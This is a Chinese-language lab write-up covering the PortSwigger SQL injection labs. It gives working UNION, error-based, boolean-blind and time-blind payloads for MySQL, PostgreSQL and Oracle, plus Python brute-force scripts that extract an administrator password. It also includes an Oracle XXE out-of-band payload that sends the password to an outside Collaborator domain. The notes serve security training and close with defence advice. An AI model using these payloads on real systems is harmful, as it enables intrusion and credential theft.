---
title: PortSwigger SQL 注入靶场整理
date: 2026-12-13
draft: false
tags:
  - sqli-labs
  - SQL注入
  - 盲注
  - Web安全
categories:
  - 靶场
description: PortSwigger靶场SQL注入 全关笔记。
---

> 环境：PortSwigger Web Security Academy 在线靶场。每个实例的库名、表名、密码都不同，文中出现的具体值仅对应当时实例。
>
> 记录方式：每关按“目标 → 判断 → payload → 结果 → 要点”整理，重点放在不同数据库的语法差异上。

## 0. 内容概览

靶场共 17 关（2 个 Apprentice、15 个 Practitioner），覆盖了 SQL 注入的主要利用面：

- UNION 联合查询：判列数、找字符列、跨表取数、单列输出多值；
- 数据库指纹与元数据查询：MySQL、PostgreSQL、Oracle 的版本、表名、字段名；
- 盲注：Cookie 布尔盲注、条件报错盲注、时间盲注；
- 带外（OOB）：Oracle 通过 XML 外部实体触发 DNS/HTTP 请求，并把数据拼进域名外带；
- 登录绕过与 WHERE 子句永真。

涉及的数据库不止 MySQL，还包括 PostgreSQL、Oracle，并在指纹对照中补充 SQL Server 与 SQLite。**同一句注入在不同数据库中写法完全不同**，这是这组靶场最核心的训练点。

| 关卡              | 技术点                         | 数据库                            |
| --------------- | --------------------------- | ------------------------------ |
| Apprentice-1    | WHERE 子句永真，取出隐藏数据           | 通用                             |
| Apprentice-2    | 注释符绕过登录                     | 通用                             |
| Practitioner-1  | UNION 查版本（`v$version`）      | Oracle                         |
| Practitioner-2  | UNION 查版本（`@@version`）      | MySQL                          |
| Practitioner-3  | `information_schema` 列表、强类型 | PostgreSQL                     |
| Practitioner-4  | `user_tables` + `ROWNUM` 列表 | Oracle                         |
| Practitioner-5  | `UNION SELECT NULL` 判列数     | 通用                             |
| Practitioner-6  | 定位字符型回显列                    | 通用                             |
| Practitioner-7  | 跨表取用户名密码                    | Oracle/PostgreSQL 系（`\|\|` 拼接） |
| Practitioner-8  | 单列拼接输出多个值                   | 同上                             |
| Practitioner-9  | Cookie 布尔盲注 + 脚本            | PostgreSQL                     |
| Practitioner-10 | Cookie 条件报错盲注               | Oracle                         |
| Practitioner-11 | 可见报错注入（CAST 强转）             | PostgreSQL                     |
| Practitioner-12 | 时间盲注（`pg_sleep`）            | PostgreSQL                     |
| Practitioner-13 | 时间盲注取数据                     | PostgreSQL                     |
| Practitioner-14 | 带外交互（XXE + DNS）             | Oracle                         |
| Practitioner-15 | 带外数据外带                      | Oracle                         |

阅读顺序建议：先看第 1、2 章的 UNION 与库识别，再看第 3 章的盲注与带外。第 4 章的方言对照可以当作速查表。

---

## 1. Apprentice

### 1.1 获取隐藏数据

**目标**：商品筛选只显示已发布商品，要求查出所有商品（包括未发布的）。
题目给出后端查询：
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```
**判断是否存在注入**：在 `category` 参数后加单引号，页面报错，说明输入被直接拼进 SQL。
![图 01：商品筛选页面，category 参数可控](images/01.png)

![图 02：加单引号触发 SQL 语法错误，确认注入存在](images/02.png)

**利用**：让 `WHERE` 条件恒真，并用注释截断后面的 `released = 1`：

```sql
?category=Gifts' or 1=1--+
```

拼接后：

```sql
SELECT * FROM products WHERE category = 'Gifts' or 1=1-- ' AND released = 1
```

`or 1=1` 恒真，`--` 注释掉 `AND released = 1`，于是返回全部商品。

![图 03：or 1=1 绕过 released 限制，靶场通过](images/03.png)

**要点**：

- 注入不一定需要复杂函数，逻辑运算符就能改变查询语义；
- 注释符用来切断后续条件，是 WHERE 注入的常规收尾；
- `--` 在 MySQL 中后面必须跟空白，URL 里常用 `--+`。

---

### 1.2 登录绕过

**目标**：绕过登录，以 administrator 身份进入。

登录成功后端的典型写法：

```sql
SELECT * FROM users WHERE username = '${userName}' AND password = '${userPwd}'
```

只要让这条查询返回一行，系统就认为登录成功。

![图 04：站点的 My account 入口](images/04.png)

![图 05：登录表单，用户名和密码都进入 SQL](images/05.png)

**利用方式**：

```sql
-- 方式一：永真
' or 1=1--+

-- 方式二：注释掉密码校验
administrator'--+
```

本题要求登录 administrator，使用第二种：

```text
用户名：administrator'--+
密码：任意
```

![图 06：注释掉密码条件后成功登录](images/06.png)

**要点**：

- 万能密码的本质是让 WHERE 恒真，或注释掉密码判断；
- `administrator'--+` 依赖用户名真实存在；
- 注释符在不同数据库中的要求不同，这是后续判断数据库类型的线索之一。

---

## 2. Practitioner：UNION 注入与库识别

### 2.1 Oracle：查询数据库版本

**目标**：通过 UNION 注入取出 Oracle 的版本号。

Oracle 与 MySQL 的差异较多，先明确规则：

1. `SELECT` 必须带 `FROM`，没有表时写 `FROM DUAL`；
2. 字符串拼接用 `||`，不是 `+`，也不是逗号分隔的 `concat()`；
3. 没有 `LIMIT`，分页用 `ROWNUM`；
4. 表名、字段名默认大写；
5. 注释用 `-- `（横杠后要有空白）或 `/* */`，没有 `#`；
6. 没有 `group_concat`，多行拼接一般用 `ROWNUM` 逐行取，或用 `LISTAGG`；
7. 普通 SELECT 环境很难堆叠执行，PL/SQL 块才支持。

![图 07：题目提示数据库为 Oracle](images/07.png)

**步骤**：

```sql
-- 先用 DUAL 验证 SELECT 语法
' and 1=(SELECT 1 FROM DUAL) -- -

-- 判断列数
' order by 2-- -

-- 查回显
' UNION SELECT 1,2 FROM DUAL-- -

-- 查版本
' UNION SELECT NULL,banner FROM v$version-- -
```

本题列数为 2，直接把 `banner` 放到第二个回显位：

```sql
' union select null, banner FROM v$version--+
```

![图 08：执行 UNION 查询版本](images/08.png)

![图 09：页面回显 Oracle 版本信息](images/09.png)

**要点**：`v$version` 是 Oracle 的系统视图，`banner` 字段包含完整版本描述。

---

### 2.2 MySQL：查询数据库版本

**目标**：取出 MySQL 的版本号。

```sql
-- 判列数
' order by 2--+

-- 查版本
' union select 1,@@version--+
```

![图 10：UNION 注入查询版本](images/10.png)

![图 11：回显 MySQL 版本](images/11.png)

**要点**：MySQL 的版本变量是 `@@version`，也可以直接 `union select version()`。

---

### 2.3 PostgreSQL：列出数据库内容

**目标**：利用商品分类的 UNION 注入，拿到 administrator 的密码并登录。

题目提示不是 Oracle。这个提示很关键，因为后面的 payload 会因为数据库方言而不同。

![图 12：单引号闭合后报错，确认注入](images/12.png)

**1. 判断列数**

```sql
' order by 3--
```

![图 13：order by 3 报错，列数为 2](images/13.png)

从注释写法也能看出不是 MySQL：MySQL 的 `--` 后必须跟空白，这里的 `--` 直接生效。

**2. 确认回显列**

```sql
' union select 1,2--
```

这条在 PostgreSQL 下会报类型错误，因为 PostgreSQL 是强类型，`UNION` 要求上下两段对应列的类型兼容，整数字面量不能直接顶到字符列上。

![图 14：数字占位导致类型不匹配](images/14.png)

改用字符串占位：

```sql
' union select 'a','b'--
```

![图 15：两个位置都能回显字符串](images/15.png)

**3. 查表名**

```sql
' union select table_name,null from information_schema.tables--
```

结果里包含大量系统表，直接看很难定位业务表。

![图 16：一次列出所有表，系统表占多数](images/16.png)

PostgreSQL 的业务表默认在 `public` schema 下，加过滤条件：

```sql
' union select table_name,null
  from information_schema.tables
  where table_schema='public'--
```

![图 17：过滤后只剩业务表](images/17.png)

**4. 查字段名**

```sql
' union select column_name,null
  from information_schema.columns
  where table_name='users_qierez'--
```

![图 18：用户表的字段名](images/18.png)

**5. 取数据**

```sql
' union select password_bleagi,username_gxtoow from users_qierez--
```

![图 19：拿到 administrator 的密码](images/19.png)

**要点**：

- PostgreSQL 强类型，UNION 的占位要匹配列类型，字符列用 `'a'`；
- 表太多时用 `table_schema='public'` 过滤；
- PostgreSQL 的多行拼接是 `string_agg(字段, '分隔符')`，不是 MySQL 的 `group_concat()`。

---

### 2.4 Oracle：列出数据库内容

**目标**：通过 UNION 注入拿到 administrator 的密码。

Oracle 没有 `information_schema`，对应的数据字典视图是：

- `user_tables`：当前用户的表；
- `user_tab_columns`：当前用户的表字段；
- `all_tables`、`all_tab_columns`：可访问的所有表。

![图 20：确认注入存在，两个位置都能回显](images/20.png)

**1. 查版本**

```sql
' UNION SELECT NULL,BANNER FROM v$version--
```

![图 21：版本回显](images/21.png)

**2. 查表名**

```sql
' UNION SELECT NULL,table_name FROM user_tables--
```

![图 22：当前用户的表](images/22.png)

**3. 查字段名**

```sql
' UNION SELECT NULL,column_name FROM user_tab_columns
  WHERE table_name='USERS_QLQJKN'--
```

![图 23：目标表的字段](images/23.png)

如果回显只允许一行，用 `ROWNUM` 配合 `NOT IN` 逐行取：

```sql
' UNION SELECT '1',column_name FROM user_tab_columns
  WHERE table_name='USERS_QLQJKN' AND ROWNUM=1--

' UNION SELECT '1',column_name FROM user_tab_columns
  WHERE table_name='USERS_QLQJKN' AND ROWNUM=1
  AND column_name NOT IN ('USERNAME_GJBDKE')--
```

**4. 取数据**

Oracle 用 `||` 拼接多个字段：

```sql
' UNION SELECT '1',USERNAME_GJBDKE||':'||PASSWORD_WUZRUW FROM USERS_QLQJKN--
```

![图 24：用户名和密码被拼成一列输出](images/24.png)

拿到 `administrator:f7wxsq0z1gcaim9840d4`，登录即可。

![图 25：登录成功后靶场通过](images/25.png)

**要点**：Oracle 注入的关键是替换系统表、用 `ROWNUM` 分页、用 `||` 拼接。

---

### 2.5 确定列数

**目标**：判断原查询返回的列数。

```sql
' union select null--
' union select null,null--
' union select null,null,null--
```

逐个增加 `null`，直到页面不再报“列数不匹配”。本题为 3 列：

```sql
Gifts' union select null,null,null--
```

![图 26：3 个 null 占位成功，列数为 3](images/26.png)

**要点**：`null` 可以匹配任意类型，是判列数最稳妥的占位符。

---

### 2.6 寻找字符型回显列

**目标**：让页面显示题目指定的随机字符串。

先判列数，再把字符串放到每一个候选位置试：

```sql
' UNION SELECT 'MD3Y6E',null,null--
' UNION SELECT null,'MD3Y6E',null--
' UNION SELECT null,null,'MD3Y6E'--
```

![图 27：字符串出现在第二个回显位，靶场通过](images/27.png)

**要点**：

- UNION 的每一列都必须类型兼容，字符串只能放进字符列；
- 数字列接收字符串会报类型错误，因此“哪里能显示字符串”本身就是一次类型探测。

---

### 2.7 从其他表取数据

**目标**：从 `users` 表取出用户名和密码。

```sql
' UNION SELECT username,password FROM users--
```

字段名与商品表不同，需要用 `||` 拼成一列方便阅读，另一列用 `NULL` 占位：

```sql
/filter?category=Gifts' UNION SELECT username||':'||password,NULL from users--
```

![图 28：页面直接列出多个账号和密码，找到 administrator](images/28.png)

**要点**：商品列表只显示两列，把一个列位留给拼好的 `用户名:密码`，可读性最好。

---

### 2.8 单列输出多个值

**目标**：回显只有一列可用时，把两个字段拼进同一列。

```sql
Pets' UNION SELECT null,username||':'||password from users--
```

![图 29：用户名与密码拼接后逐行输出](images/29.png)

拿到 `administrator:afbkdc9ibx3zkrrthmpr`，登录。

**要点**：

- Oracle、PostgreSQL、SQLite 用 `||` 拼接；
- MySQL 用 `concat()`，SQL Server 用 `+`；
- 拼接符选错会直接报语法错误或类型错误，这也是判断数据库的线索。

---

## 3. Practitioner：盲注与带外

### 3.1 Cookie 布尔盲注（PostgreSQL）

**目标**：注入点在 Cookie 的 `TrackingId`，已知表 `users`、字段 `username`、`password`，要求取出 administrator 的密码。

![图 30：题目说明注入点是 Cookie](images/30.png)

正常请求会返回 `Welcome back`，这就是布尔盲注的“真”标志。

![图 31：正常页面回显 Welcome back](images/31.png)

在 Burp 中抓包，可以看到 `TrackingId` 被带进查询：

![图 32：请求中的 TrackingId](images/32.png)

加单引号后页面变化，说明存在注入：

![图 33：修改 TrackingId 加单引号探测](images/33.png)

**1. 猜密码长度**

```sql
'and (select length(password) from users where username='administrator')>10--
```

配合二分法得到长度为 20。

![图 34：长度判断，最终确定为 20](images/34.png)

**2. 逐字符猜解**

```sql
'and ascii(substring((select password from users where username='administrator'),1,1))>100--
```

手工确认第一个字符后，用脚本二分：

![图 35：逐字符判断的请求与响应](images/35.png)

```python
import requests

BASE = "https://<instance>.web-security-academy.net/"
SESSION = "<session cookie>"
PREFIX = "<TrackingId 原值>"
MARK = "Welcome back"

def cond(payload):
    cookies = {"TrackingId": PREFIX + payload, "session": SESSION}
    r = requests.get(BASE, cookies=cookies, timeout=15)
    return MARK in r.text

def guess_length(expr, hi=64):
    lo = 0
    while lo < hi:
        mid = (lo + hi) // 2
        if cond(f"' AND (SELECT LENGTH(({expr})))>{mid}--"):
            lo = mid + 1
        else:
            hi = mid
    return lo

def guess_char(expr, pos):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if cond(f"' AND ASCII(SUBSTRING(({expr}),{pos},1))>{mid}--"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

expr = "SELECT password FROM users WHERE username='administrator'"
n = guess_length(expr)
pwd = "".join(guess_char(expr, i) for i in range(1, n + 1))
print(pwd)
```

![图 36：脚本输出的密码](images/36.png)

用拿到的密码登录 administrator，靶场通过：

![图 37：以 administrator 登录成功](images/37.png)

**要点**：

- 布尔盲注的前提是找到稳定的“真/假”标志，例如固定关键字、状态码、响应长度；
- `substring()` 在 PostgreSQL/MySQL 中均可用，Oracle 用 `substr()`；
- 实例重置后密码会变，脚本里的 URL、session、TrackingId 都要同步更新。

---

### 3.2 Cookie 条件报错盲注（Oracle）

**目标**：页面没有布尔差异，但可以让数据库在条件成立时主动报错，用状态码判断真假。

![图 38：条件报错盲注关卡](images/38.png)

**Oracle 模板**：

```sql
'||(SELECT CASE WHEN (条件) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

条件为真时执行 `1/0`，触发 `ORA-01476: divisor is equal to zero`，页面返回 500；条件为假时返回空串，页面正常。

**1. 验证模板**

```sql
' || (SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual) ||'   -- 200
' || (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual) ||'   -- 500
```

**2. 猜长度**

```sql
' || (SELECT CASE WHEN (LENGTH((SELECT password FROM users WHERE username='administrator'))=20)
      THEN TO_CHAR(1/0) ELSE '' END FROM dual) ||'
```

**3. 逐字符**

```sql
' || (SELECT CASE WHEN (ascii(substr((SELECT password FROM users
      WHERE username='administrator'),1,1))=56)
      THEN TO_CHAR(1/0) ELSE '' END FROM dual) ||'
```

![图 39：条件为真时页面返回 500](images/39.png)

脚本与 3.1 相同，只把判断条件改成状态码：

```python
def cond(payload):
    cookies = {"TrackingId": PREFIX + payload, "session": SESSION}
    r = requests.get(BASE, cookies=cookies, timeout=15)
    return r.status_code == 500

def build(expr, pos, mid):
    return (f"'||(SELECT CASE WHEN (ASCII(SUBSTR(({expr}),{pos},1))>{mid}) "
            f"THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'")
```

![图 40：脚本输出的完整密码](images/40.png)

**要点**：

- 条件报错盲注不依赖页面内容，只依赖状态码，适合“页面完全一致”的场景；
- Oracle 的 `1/0` 是稳定的报错源，也可以用 `utl_http.request` 触发异常；
- 尽量用 `||'` 闭合原字符串，不要依赖注释，减少语法错误。

---

### 3.3 可见报错注入（PostgreSQL）

**目标**：页面直接显示数据库报错，利用类型转换错误把查询结果带出来。

**1. 指纹判断**

```sql
' and sleep(5)          -- 报错：函数不存在，不是 MySQL
'||(SELECT '' FROM dual)||'   -- 报错：dual 不存在，不是 Oracle
' || pg_sleep(5)        -- 延迟约 5 秒，确定为 PostgreSQL
```

![图 41：sleep 函数不存在](images/41.png)

![图 42：dual 表不存在](images/42.png)

![图 43：pg_sleep 生效，确认 PostgreSQL](images/43.png)

**2. 用 CAST 制造类型错误**

```sql
' AND 1=CAST((SELECT current_database()) AS int)--
```

PostgreSQL 会报 `invalid input syntax for type integer`，并把库名带进错误信息。

**3. 处理长度限制**

本题对 `TrackingId` 的长度有限制，payload 过长会被截断，报错会变成 `Unterminated string literal`。处理办法：

- 删掉 `TrackingId` 原有的值，只保留 payload；
- 压缩写法：`CAST(x AS int)` 改为 `x::int`；
- 进一步用 `::bool` 代替 `::int`，省掉 `1=`；
- 引号后、`--` 前不留多余空格。

```sql
' AND (SELECT current_database())::int--
' AND (SELECT current_database())::bool--
```

**4. 取密码**

类型转换要求标量子查询只返回一行，否则报 `more than one row returned by a subquery`，报错里没有数据。用 `LIMIT` 限制：

```sql
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

多行时用 `LIMIT n OFFSET m` 翻页。

![图 44：报错中带出 administrator 的密码](images/44.png)

**要点**：

- 报错注入的核心是“让错误信息包含查询结果”；
- PostgreSQL 的 `CAST(... AS int)` 和 `::int` 等价，后者更短；
- 输入长度受限时，优先删冗余、缩短函数名、去掉空格。

---

### 3.4 时间盲注（PostgreSQL）

**目标**：让查询延迟 10 秒以上。

已知数据库为 PostgreSQL，直接在 Cookie 中拼接：

```sql
' || pg_sleep(11)--
```

![图 45：时间盲注关卡](images/45.png)

在 Burp 中修改 `TrackingId` 后转发，响应延迟约 11 秒。

![图 46：pg_sleep 造成延迟](images/46.png)

**各数据库的延时函数**：

| 数据库 | 函数 | 示例 |
| --- | --- | --- |
| MySQL | `SLEEP()` | `' AND SLEEP(5)--` |
| PostgreSQL | `pg_sleep()` | `' \|\| pg_sleep(5)--` |
| Oracle | `dbms_pipe.receive_message` | `' AND 1=(SELECT 1 FROM dual WHERE dbms_pipe.receive_message(('a'),5)=1)--` |
| SQL Server | `WAITFOR DELAY` | `'; WAITFOR DELAY '0:0:5'--` |
| SQLite | 无原生 sleep | 用 `randomblob()` 等重查询拖时间 |

---

### 3.5 时间盲注取数据

**目标**：在时间盲注下取出 administrator 的密码。

![图 47：时间盲注取数据关卡](images/47.png)

先确认注入与闭合：

```sql
' || pg_sleep(5)--
```

延迟约 5 秒，说明存在时间盲注，闭合符为单引号。

![图 48：确认延时](images/48.png)

**1. 验证条件模板**

```sql
' || (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)--
' || (SELECT CASE WHEN (1=2) THEN pg_sleep(5) ELSE pg_sleep(0) END)--
```

第一条延迟，第二条立即返回，模板可用。

**2. 猜长度**

```sql
' || (SELECT CASE WHEN (LENGTH((SELECT password FROM users
      WHERE username='administrator'))>10)
      THEN pg_sleep(5) ELSE pg_sleep(0) END)--
```

![图 49：长度判断](images/49.png)

**3. 逐字符**

```sql
'||(SELECT CASE WHEN (ASCII(SUBSTRING((SELECT password FROM users
     WHERE username='administrator'),1,1)))=101)
     THEN pg_sleep(5) ELSE pg_sleep(0) END)--
```

![图 50：第一个字符的 ASCII 为 101，即 e](images/50.png)

脚本只需把判断条件换成耗时：

```python
import time

def cond(payload):
    cookies = {"TrackingId": PREFIX + payload, "session": SESSION}
    start = time.time()
    requests.get(BASE, cookies=cookies, timeout=15)
    return time.time() - start > 5
```

![图 51：脚本输出完整密码](images/51.png)

**要点**：时间盲注每次判断都要等延时，实际耗时远高于布尔盲注，能用布尔或报错时优先用前者。

---

### 3.6 带外交互（Oracle OOB）

**目标**：页面无回显、时间盲注不可用，让数据库主动向外部发起 DNS 请求。

![图 52：带外交互关卡](images/52.png)

PortSwigger 的 SQL 注入速查表给出了 Oracle 的带外 payload，利用 `XMLTYPE` 解析外部实体：

![图 53：速查表中的 Oracle 带外 payload](images/53.png)

**步骤**：

1. Burp 抓包，发送到 Repeater；

![图 54：抓取请求](images/54.png)

2. 打开 Burp Collaborator，复制公共服务器的域名，形如 `<随机串>.oastify.com`；

![图 55：Collaborator 公共服务器地址](images/55.png)

3. 构造 payload：

```sql
'UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://<collaborator域名>/"> %remote;]>'),'/l') FROM dual--
```

4. 对整个 payload 做 URL 编码后再发送。不编码时，空格、分号等字符会破坏 HTTP 请求，常见结果是 500。

![图 56：URL 编码后的 payload](images/56.png)

5. 回到 Collaborator 点击 Pull now，可以看到 DNS 查询记录。

![图 57：Collaborator 收到 DNS 请求，确认带外可用](images/57.png)

**要点**：

- 带外适用于无回显、无时间差异的场景；
- Oracle 的入口是 `EXTRACTVALUE` + `XMLTYPE` 的 XXE；
- payload 必须 URL 编码，尤其是分号和空格。

---

### 3.7 带外数据外带

**目标**：在上一关的基础上，把查询结果拼进域名，通过 DNS 带出。

![图 58：带外数据外带关卡](images/58.png)

payload 模板：

```sql
'UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.<collaborator域名>/"> %remote;]>'),'/l') FROM dual--
```

数据库解析 XML 时会请求 `http://<密码>.<collaborator域名>/`，DNS 查询的子域名就是密码。

![图 59：Collaborator 记录中的子域名即 administrator 的密码](images/59.png)

**要点**：

- 外带数据受域名长度、字符集限制，密码这类短字符串最合适；
- payload 同样需要 URL 编码，尤其是分号、空格；
- 每次外带一个值，多值需要多次请求或拼接分隔符；
- 这条链同时利用了 SQL 注入与 XXE。

---

## 4. 跨数据库差异对照

### 4.1 基础语法

| 功能 | MySQL | PostgreSQL | Oracle | SQL Server | SQLite |
| --- | --- | --- | --- | --- | --- |
| 版本 | `@@version` / `version()` | `version()` | `v$version` | `@@version` | `sqlite_version()` |
| 当前库 | `database()` | `current_database()` | `ora_database_name` | `db_name()` | 无（文件即库） |
| 字符串拼接 | `concat(a,b)` | `a \|\| b` | `a \|\| b` | `a + b` | `a \|\| b` |
| 分页 | `LIMIT n` | `LIMIT n OFFSET m` | `ROWNUM` / `FETCH FIRST` | `TOP n` / `OFFSET` | `LIMIT n` |
| 注释 | `#`、`-- `、`/* */` | `--`、`/* */` | `--`、`/* */` | `--`、`/* */` | `--`、`/* */` |
| 多行合并 | `group_concat()` | `string_agg()` | `LISTAGG()` | `STRING_AGG()` | `group_concat()` |

### 4.2 报错、延时与系统表

| 功能 | MySQL | PostgreSQL | Oracle | SQL Server | SQLite |
| --- | --- | --- | --- | --- | --- |
| 报错 | `updatexml` / `extractvalue` / `floor` | `CAST(x AS int)` | `TO_CHAR(1/0)` | `CONVERT(int,x)` | 无稳定报错函数 |
| 延时 | `SLEEP(5)` | `pg_sleep(5)` | `dbms_pipe.receive_message` | `WAITFOR DELAY` | 重查询 |
| 系统表 | `information_schema` | `information_schema` / `pg_catalog` | `user_tables` / `user_tab_columns` | `sysobjects` / `syscolumns` | `sqlite_master` |
| 堆叠 | 需驱动支持 | 需驱动支持 | 一般需 PL/SQL | 常见 | 支持 |

### 4.3 指纹判断顺序

1. 看报错信息里的关键字（`PostgreSQL`、`ORA-`、`Microsoft`、`SQLite`）；
2. 试 `@@version`（MySQL/SQL Server 可用）；
3. 试 `pg_sleep`（PostgreSQL）；
4. 试 `FROM dual`（Oracle）；
5. 试 `sqlite_master`（SQLite）。

更稳妥的方式是用“语法特征”判断，而不是只看报错文字，因为生产环境常常关闭报错。

---

## 5. 通用方法与注意事项

1. **先判闭合，再判类型**。单引号、双引号、括号、`--` 注释是否生效，决定后续所有 payload 的写法。
2. **强类型数据库不能随便用数字占位**。PostgreSQL、Oracle 的 UNION 要求列类型匹配，字符列用 `'a'` 或 `NULL`。
3. **注释写法因库而异**。MySQL 的 `--` 必须跟空白，Oracle 没有 `#`，这些差异本身就是指纹。
4. **盲注先找“锚点”**。布尔盲注找固定的页面关键字；报错盲注找稳定状态码；时间盲注先测基线。
5. **输入可能被截断**。Cookie、Header 都有长度限制，payload 过长会报 `Unterminated string literal`，需要删冗余、压缩写法。
6. **标量子查询必须只返回一行**。报错注入里多行会报 `more than one row`，用 `LIMIT` 或 `ROWNUM` 控制。
7. **每个实例的数据都不同**。库名、表名、字段名、密码都是随机生成的，脚本里的 URL、session、TrackingId 每次都要换。
8. **优先手工确认，再写脚本**。二分脚本逻辑错了会安静地输出错误结果，先用已知条件验证真假分支。
9. **带外 payload 要编码**。分号、空格在 HTTP 头里会破坏请求，URL 编码后再发。
10. **OOB 依赖出网**。目标不能出网时，带外注入不可用，只能回到布尔或时间盲注。

---

## 6. 总结：

**（1）数据库不止 MySQL。** 这组靶场真正打通的是“换一种数据库还能不能打”：Oracle 要 `FROM DUAL`、用 `user_tables`、用 `ROWNUM` 分页、用 `||` 拼接；PostgreSQL 是强类型、业务表在 `public` schema、拼接用 `string_agg`、延时用 `pg_sleep`、报错用 `CAST`；MySQL 的 `@@version`、`information_schema`、`group_concat` 只是其中一种写法。把 MySQL 的 payload 直接套到别的库上，多数时候会得到语法错误或类型错误，而不是数据。
**（2）注入能力从“背 payload”变成了“识别方言 + 构造等价语句”。** 同一目标——查版本——在五种数据库里是五条完全不同的语句。真正可迁移的能力是：先通过报错、函数、系统表判断数据库类型，再按该库的语法重写查询。
**（3）盲注有四条通道。** 布尔差异、条件报错、时间延迟、带外请求，分别对应不同的页面表现。选择顺序应当是：有回显用 UNION，有报错用报错注入，有真假差异用布尔，什么都没有再考虑时间或带外。
**（4）脚本化是盲注的必需品。** 一个 20 位密码手工猜要几百次请求，二分法把每个字符压到 7 次以内，脚本负责循环和拼接。但脚本必须建立在“真假条件已经手工验证”的前提下，否则只会更快地得到错误答案。
**（5）防御的落点是参数化。** 这些关卡能成立，都是因为用户输入被拼进了 SQL 结构。预编译把数据和语句分开，`ORDER BY`、表名这类标识符用白名单，才是根本修复；WAF 和过滤只能提高门槛。
**（6）跨库知识是可以复用的。** 掌握了 Oracle、PostgreSQL、SQL Server、SQLite 的元数据表、字符串函数和延时函数之后，遇到陌生数据库时也有了一套可以逐项验证的清单，而不是只能依赖某一种数据库的经验。
